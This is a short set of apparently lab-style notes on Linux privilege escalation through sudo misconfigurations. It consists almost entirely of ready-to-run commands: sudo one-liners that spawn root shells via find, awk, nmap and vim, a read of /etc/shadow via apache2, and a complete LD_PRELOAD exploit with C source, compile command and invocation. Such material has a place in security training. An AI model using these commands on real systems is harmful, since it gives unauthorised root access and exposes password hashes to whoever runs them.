1. In command prompt type: **sudo -l**
2. From the output, notice the list of programs that can run via sudo.

Search in GTFO Bins

->>
1. **sudo apache2 -f /etc/shadow** 
2. **sudo find /bin -name nano -exec /bin/sh \;** 
3. **sudo awk 'BEGIN {system("/bin/sh")}'**
4. **echo "os.execute('/bin/sh')" > shell.nse && sudo nmap --script=shell.nse**
5. **sudo vim -c '!sh'**


->>
1. Open a text editor and type:
**#include <stdio.h>**
**#include <sys/types.h>**
**#include <stdlib.h>**
**void _init() {**
    **unsetenv("LD_PRELOAD");**
    **setgid(0);**
    **setuid(0);**
    **system("/bin/bash");**
**}**

2. Save the file as x.c
3. In command prompt type: **gcc -fPIC -shared -o /tmp/x.so x.c -nostartfiles**
4. In command prompt type: **sudo LD_PRELOAD=/tmp/x.so apache2**
5. In command prompt type: **id**


-->

